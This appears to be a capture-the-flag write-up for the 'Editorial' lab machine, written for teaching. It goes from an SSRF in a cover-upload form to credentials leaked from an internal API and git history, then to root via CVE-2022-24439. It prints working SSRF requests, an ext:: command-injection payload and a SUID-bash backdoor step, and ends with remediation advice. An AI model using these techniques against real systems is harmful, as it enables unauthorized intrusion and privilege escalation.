<img src="Images/Editorial%20-%20logo.png" width="240">


## Attack Chain

```
nmap → SSH (22) + nginx (80), vhost editorial.htb
└─► Upload cover feature (bookurl) → SSRF
 └─► Port fuzzing through SSRF → internal API on port 5000
  └─► /api/latest/metadata/messages/authors → dev credentials
   └─► SSH as dev → user.txt
    └─► git log / git show in ~/apps/.git → prod credentials
     └─► su prod + sudo clone_prod_change.py (GitPython)
      └─► CVE-2022-24439 (ext:: URL) → command execution as root
       └─► SUID bash → root.txt
```

## Table of Contents

- [Attack Chain](#attack-chain)
- [Enumeration](#enumeration)
    - [Nmap](#nmap)
    - [Web](#web)
- [Foothold](#foothold)
    - [Probing localhost through the SSRF](#probing-localhost-through-the-ssrf)
    - [Internal API on port 5000](#internal-api-on-port-5000)
- [Privilege Escalation](#privilege-escalation)
    - [dev → prod (git history)](#dev--prod-git-history)
    - [prod → root (CVE-2022-24439)](#prod--root-cve-2022-24439)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---
# Enumeration

## Nmap

```
nmap -sVC 10.129.*.* -oA scans/editorial

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0dedb29ce253fbd4c8c1196e7580d864 (ECDSA)
|_  256 0fb9a7510e00d57b5b7c5fbf2bed53a0 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://editorial.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Two services were exposed: SSH on port 22 and an nginx web server on port 80. The web server redirected to the `editorial.htb` virtual host, which we added to our hosts file.

```
echo '10.129.*.* editorial.htb' | tee -a /etc/hosts
```

## Web

The website featured a book publishing page with an upload form. One of the options let us provide a URL for the book cover instead of a file, so we tested it against a server-side request forgery (SSRF).

We started a local HTTP server and submitted its address in the `bookurl` field:

```
python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.*.* - - [25/Dec/2026 02:15:00] "GET / HTTP/1.1" 200 -
```

The callback confirmed the application was fetching arbitrary URLs server-side. The feature was vulnerable to SSRF.

# Foothold

## Probing localhost through the SSRF

We pointed the `bookurl` field at `127.0.0.1` to see how the server behaved when reaching itself:

```
POST /upload-cover HTTP/1.1
Host: editorial.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundaryfeb6d9d62176578e4af7c202fdeea52a
Content-Length: 347
Origin: http://editorial.htb
Connection: keep-alive
Referer: http://editorial.htb/upload
Priority: u=0

------geckoformboundaryfeb6d9d62176578e4af7c202fdeea52a
Content-Disposition: form-data; name="bookurl"

http://127.0.0.1
------geckoformboundaryfeb6d9d62176578e4af7c202fdeea52a
Content-Disposition: form-data; name="bookfile"; filename=""
Content-Type: application/octet-stream


------geckoformboundaryfeb6d9d62176578e4af7c202fdeea52a--
```

```
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Date: Fri, 25 Dec 2026 01:19:04 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Content-Length: 61

/static/images/unsplash_photo_1630734277837_ebe62757b6e0.jpeg
```

When the request failed, the server returned a default placeholder image. No data from the internal service was returned, so we used Burp Intruder to fuzz every port and grepped for the `.jpeg` extension: any response that did **not** return the default placeholder would indicate a live internal service on that port.

After a while, we discovered that port 5000 was exposed internally.

## Internal API on port 5000

Pointing the SSRF at `http://127.0.0.1:5000` returned a different image path instead of the placeholder, confirming a service was listening there:

```
POST /upload-cover HTTP/1.1
Host: editorial.htb
...

------geckoformboundaryfeb6d9d62176578e4af7c202fdeea52a
Content-Disposition: form-data; name="bookurl"

http://127.0.0.1:5000
...
```

```
HTTP/1.1 200 OK

static/uploads/c42807de-e0a6-437e-8fe0-e86ddaa392d3
```

Opening the returned path in a new tab downloaded a file. It turned out to be the API documentation, listing the available internal endpoints:

```json
{
  "messages": [
    {
      "promotions": {
        "description": "Retrieve a list of all the promotions in our library.",
        "endpoint": "/api/latest/metadata/messages/promos",
        "methods": "GET"
      }
    },
    {
      "coupons": {
        "description": "Retrieve the list of coupons to use in our library.",
        "endpoint": "/api/latest/metadata/messages/coupons",
        "methods": "GET"
      }
    },
    {
      "new_authors": {
        "description": "Retrieve the welcome message sended to our new authors.",
        "endpoint": "/api/latest/metadata/messages/authors",
        "methods": "GET"
      }
    },
    {
      "platform_use": {
        "description": "Retrieve examples of how to use the platform.",
        "endpoint": "/api/latest/metadata/messages/how_to_use_platform",
        "methods": "GET"
      }
    }
  ],
  "version": [
    {
      "changelog": {
        "description": "Retrieve a list of all the versions and updates of the api.",
        "endpoint": "/api/latest/metadata/changelog",
        "methods": "GET"
      }
    },
    {
      "latest": {
        "description": "Retrieve the last version of api.",
        "endpoint": "/api/latest/metadata",
        "methods": "GET"
      }
    }
  ]
}
```

The `new_authors` endpoint looked promising, as the welcome message sent to new authors often contains their initial credentials. We changed the SSRF URL to hit `http://127.0.0.1:5000/api/latest/metadata/messages/authors` and retrieved the downloaded file:

```
cat eaf2fa84-0192-41c0-b6ef-4a7736797d9a | jq
{
  "template_mail_message": "Welcome to the team! We are thrilled to have you on board and can't wait to see the incredible content you'll bring to the table.\n\nYour login credentials for our internal forum and authors site are:\nUsername: dev\nPassword: <REDACTED>\nPlease be sure to change your password as soon as possible for security purposes.\n\nDon't hesitate to reach out if you have any questions or ideas - we're always here to support you.\n\nBest regards, Editorial Tiempo Arriba Team."
}
```

The message leaked credentials for the `dev` user:

```
dev : <REDACTED>
```

These credentials were reused for SSH, giving us our first shell:

```
ssh dev@editorial.htb
dev@editorial.htb's password: <REDACTED>
```

`user.txt` was now within reach.

# Privilege Escalation

## dev → prod (git history)

In `dev`'s home directory we found an `apps` folder containing a git repository. Reviewing the commit history revealed interesting changes made by `dev-carlos.valderrama`:

```
dev@editorial:~/apps/.git$ git log
commit 8ad0f3187e2bda88bba85074635ea942974587e8 (HEAD -> master)
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 21:04:21 2023 -0500

    fix: bugfix in api port endpoint

commit dfef9f20e57d730b7d71967582035925d57ad883
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 21:01:11 2023 -0500

    change: remove debug and update api port

commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev

    * To use development environment.

commit 1e84a036b2f33c59e2390730699a488c65643d28
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:51:10 2023 -0500

    feat: create api to editorial info

    * It (will) contains internal info about the editorial, this enable
       faster access to information.

commit 3251ec9e8ffdd9b938e83e3b9fbf5fd1efa9bbb8
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:48:43 2023 -0500

    feat: create editorial app

    * This contains the base of this project.
    * Also we add a feature to enable to external authors send us their
       books and validate a future post in our editorial.
```

The commit `change(api): downgrading prod to dev` strongly hinted that a previous version of the welcome mail held different credentials. Inspecting that commit showed the API message before the downgrade, exposing the `prod` credentials:

```
dev@editorial:~/apps/.git$ git show b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae

<SNIP>
-        'template_mail_message': "...Username: prod\nPassword: <REDACTED>..."
+        'template_mail_message': "...Username: dev\nPassword: <REDACTED>..."
```

```
prod : <REDACTED>
```

We switched to the `prod` user:

```
dev@editorial:~/apps/.git$ su prod
Password: <REDACTED>
prod@editorial:/home/dev/apps/.git$
```

## prod → root (CVE-2022-24439)

Checking `prod`'s sudo rights revealed a Python script that could be run as root with an arbitrary argument:

```
prod@editorial:~$ sudo -l
[sudo] password for prod:
Matching Defaults entries for prod on editorial:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User prod may run the following commands on editorial:
    (root) /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py *
```

```python
prod@editorial:~$ cat /opt/internal_apps/clone_changes/clone_prod_change.py
#!/usr/bin/python3

import os
import sys
from git import Repo

os.chdir('/opt/internal_apps/clone_changes')

url_to_clone = sys.argv[1]

r = Repo.init('', bare=True)
r.clone_from(url_to_clone, 'new_changes', multi_options=["-c protocol.ext.allow=always"])
```

The script passed our fully controlled argument straight into GitPython's `clone_from`, and crucially it explicitly allowed the `ext` protocol (`protocol.ext.allow=always`). This is **CVE-2022-24439**: in vulnerable versions of GitPython the clone URL is passed to the git CLI without sanitisation, so an attacker-controlled `ext::` URL executes arbitrary commands. Since the script runs as root, any command we injected would run as root as well.

First, we created a payload that copies `bash` and sets the SUID bit on the copy:

```
prod@editorial:~$ cat /tmp/evil.sh
cp /bin/bash /tmp/evil && chmod 4755 /tmp/evil
```

Then we triggered it through the sudo script, abusing the `ext::` protocol to run our script (the `%` acts as a space separator inside the `ext::` URL):

```
prod@editorial:~$ sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py "ext::bash -c bash% /tmp/evil.sh"
```

The SUID bash was created:

```
prod@editorial:~$ ls /tmp
evil
```

Running it with `-p` kept the effective UID of the owner (root), dropping us into a root shell:

```
prod@editorial:~$ /tmp/evil -p
evil-5.1# id
uid=1000(prod) gid=1000(prod) euid=0(root) groups=1000(prod)
```

With `euid=0`, we had full control over the host and could read `root.txt`. **Machine rooted.**

> [!TIP]
> **Machine rooted**


## Findings

|Finding|Severity|Impact|Remediation|
|---|---|---|---|
|`sudo` script calling GitPython `clone_from` with the `ext` protocol allowed (CVE-2022-24439)|Critical|Arbitrary command execution as root, full host compromise|Update GitPython to ≥ 3.1.30, never allow `protocol.ext`, and avoid running a user-controlled clone as root|
|SSRF in the cover upload feature (`bookurl`)|High|Internal port scanning and access to an internal-only API|Validate and whitelist outbound URLs, reject loopback and private IP ranges|
|Hardcoded credentials in an internal API message|High|Initial foothold as `dev`|Remove plaintext credentials from API responses and template mails, rotate the exposed secrets|
|Credentials leaked in git history|Medium|Lateral movement from `dev` to `prod`|Purge secrets from history, rotate them, and never commit credentials|


# Remediation

|Vulnerability|Remediation|
|---|---|
|SSRF in cover upload (`bookurl`)|Validate and whitelist outbound destinations, reject loopback (`127.0.0.0/8`) and RFC 1918 private ranges, and resolve the hostname before the request to prevent DNS rebinding|
|Hardcoded credentials in internal API message|Never ship plaintext credentials in API responses or template mails, generate unique onboarding secrets, and rotate the exposed `dev` password|
|Credentials in git history|Purge the secrets from the entire history (e.g. `git filter-repo`), rotate the `prod` password, and keep secrets out of source control via a secrets manager|
|GitPython `ext` protocol RCE (CVE-2022-24439)|Update GitPython to ≥ 3.1.30, remove `protocol.ext.allow=always`, validate the clone URL against an allowlist, and stop running the clone as root through sudo|

# Cleanup

| Artefact                                       | Action                                                                          |
| ---------------------------------------------- | ------------------------------------------------------------------------------- |
| `/tmp/evil.sh`                                 | Remove the payload script                                                       |
| `/tmp/evil`                                    | Remove the SUID bash copy                                                       |
| `/opt/internal_apps/clone_changes/new_changes` | Remove the directory created by the sudo clone script                           |
| Uploaded cover artefacts                       | Remove the test images uploaded through the SSRF probing (`static/uploads/...`) |


<div align="center">
  <img src="Images/Editorial%20-%20pwned.png" width="600" alt="Editorial has been Pwned">
</div>
